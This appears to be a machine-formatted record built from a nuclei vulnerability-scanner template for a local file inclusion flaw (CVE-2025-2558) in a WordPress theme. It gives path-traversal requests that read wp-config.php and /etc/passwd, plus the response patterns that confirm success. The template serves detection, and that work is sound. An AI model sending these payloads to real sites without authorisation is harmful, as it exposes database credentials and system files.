# Slot: 43cf2af90beeccb2
## Domain
security/nuclei/high

## Invariant
WordPress The Wound Theme <= 0.0.1 - Local File Inclusion

## Context
tags: cve, cve2025, wordpress, wp-theme, lfi, the-wound, wpscan, vuln
cwe: CWE-98
provenance: nuclei-templates/http/cves/2025/CVE-2025-2558.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/wp-content/themes/the-wound/style.css']
- mimic:http_request method=GET paths=['{{BaseURL}}/wp-content/themes/the-wound/force_download.php?file=../../../wp-config.php', '{{BaseURL}}/wp-content/themes/the-wound/force_download.php?file=/etc/passwd']

## Gate
- dsl part=body values=['status_code == 200', "compare_versions(version, '<= 0.0.1')"] cond=and
- dsl part=body values=['status_code == 200', "regex('root:.*:0:0:', body)"] cond=and
- dsl part=body values=['status_code == 200', 'contains_all(body, "DB_NAME", "DB_PASSWORD")'] cond=and

## Embedding
/OcH/Bzr8wj8+xQLCAjx/QcK6PgXBhTo6/f/7vzL+vH2/hgK9wrvDf4P7wT98hT+Bf4K7P8bBvYZCOoPDQTFFgUG9/j8B+AIGRkFDAn59vz8CPT2BPoICQ0D+Nse9eL2GPv1f+Pw+/IcD/v4BvkQ/P/dB+r1BRcFA/MP/wAPEAwdEwIBAAMD/fsIBvD5BOb59x/jGPv27Q3pD/UUDQH6Dxn6/R/15vwQCfkC8hQA9gf5BwYKCgX2EPb0CQEXE/jp7+8RAf3z/OAi9/sR6wj87vjt+AUN/vr+9RkdEPMD8JPy9Pz09An98xMj/v7tBfgd7fgGC/Xv8/30LxcG2fkTA9YGAf4ABBP/BvjrE/UC/wcFDvn9DBvw6gP28/z5Fe4JCxL0Lvf3FAboBAb+AQD2HQAE+foRAvAj//rr9vIM86QMGRH0+A3k8vv7Bfn9AQYF+hL49PpCDPr4CwcFCfYHCP8J/wkLEe/4E+gI9+YQBgoBGhEB+gcNCPIEBAICBRLw

## Metadata
- source: marked
- severity: high
